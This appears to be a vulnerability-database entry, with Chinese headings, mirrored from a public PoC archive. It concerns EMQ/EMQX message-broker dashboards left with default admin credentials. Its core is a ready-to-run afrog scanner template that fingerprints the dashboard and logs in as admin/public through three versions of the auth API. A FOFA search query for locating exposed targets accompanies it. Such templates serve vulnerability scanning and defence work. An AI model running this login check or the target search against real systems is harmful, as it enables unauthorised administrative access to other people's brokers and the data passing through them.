---
title: 'EMQ-default-password: EMQ Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EMQ default password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/emq-default-password.yaml
biupoc_url: https://poc.biu.life/ti/d_Rv-EQd7kZdWLWETBAmRs5JppTD_l4DgTpS6j_94QIVz5JEVdnA1_wL0eL2yWCS0z1oKJMGX8E
references:
- https://github.com/emqx/emqx/discussions/6901
- https://docs.emqx.com/en/emqx/latest/dashboard/introduction.html
- https://techoverflow.net/2022/09/27/what-is-the-emqx-default-username-password/
- https://docs.emqx.com/en/emqx/latest/getting-started/getting-started.html
- https://ee-doc-en.readthedocs.io/zh/latest/plugins.html
- https://github.com/emqx/emqx/issues/8627
- https://docs.aws.amazon.com/iot-sitewise/latest/userguide/configure-emqx-broker.html
---

# EMQ-default-password: EMQ Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d_Rv-EQd7kZdWLWETBAmRs5JppTD_l4DgTpS6j_94QIVz5JEVdnA1_wL0eL2yWCS0z1oKJMGX8E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EMQ default password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EMQ default admin credentials were discovered.fofa: icon_hash="-670975485"

## PoC

```yaml
id: EMQ-default-password

info:
  name: EMQ Default Password
  author: li1u.
  severity: high
  verified: true
  description: |-
    EMQ default admin credentials were discovered.
    fofa: icon_hash="-670975485"
  tags: emq,default-login
  created: 2024/02/28

rules:
  r3:
    request:
      method: GET
      path: /
    expression: response.body.ibcontains(b'<title>Dashboard</title>')
    stop_if_mismatch: true
  r0:
    request:
      method: POST
      path: /api/v4/auth
      Content-Type: application/json
      body: '{"username":"admin","password":"public"}'
    expression: response.content_type.contains("application/json") && response.body.bcontains(b'"code":0')
    stop_if_match: true
  r1:
    request:
      method: POST
      path: /api/v3/auth
      Content-Type: application/json
      body: '{"username":"admin","password":"public"}'
    expression: response.content_type.contains("application/json") && response.body.bcontains(b'"code":0')
    stop_if_match: true
  r2:
    request:
      method: POST
      path: /api/v2/auth
      Content-Type: application/json
      body: '{"username":"admin","password":"public"}'
    expression: response.content_type.contains("application/json") && response.body.bcontains(b'"code":0') && response.body.bcontains(b'"result":[]')
    stop_if_match: true
expression: r3() && (r0() || r1() || r2())
```

独立文件：[`pocs/2025/2025_emq-default-password-emq-default-password.yaml`](../../pocs/2025/2025_emq-default-password-emq-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/emq-default-password.yaml
- https://github.com/emqx/emqx/discussions/6901
- https://docs.emqx.com/en/emqx/latest/dashboard/introduction.html
- https://techoverflow.net/2022/09/27/what-is-the-emqx-default-username-password/
- https://docs.emqx.com/en/emqx/latest/getting-started/getting-started.html
- https://ee-doc-en.readthedocs.io/zh/latest/plugins.html
- https://github.com/emqx/emqx/issues/8627
- https://docs.aws.amazon.com/iot-sitewise/latest/userguide/configure-emqx-broker.html
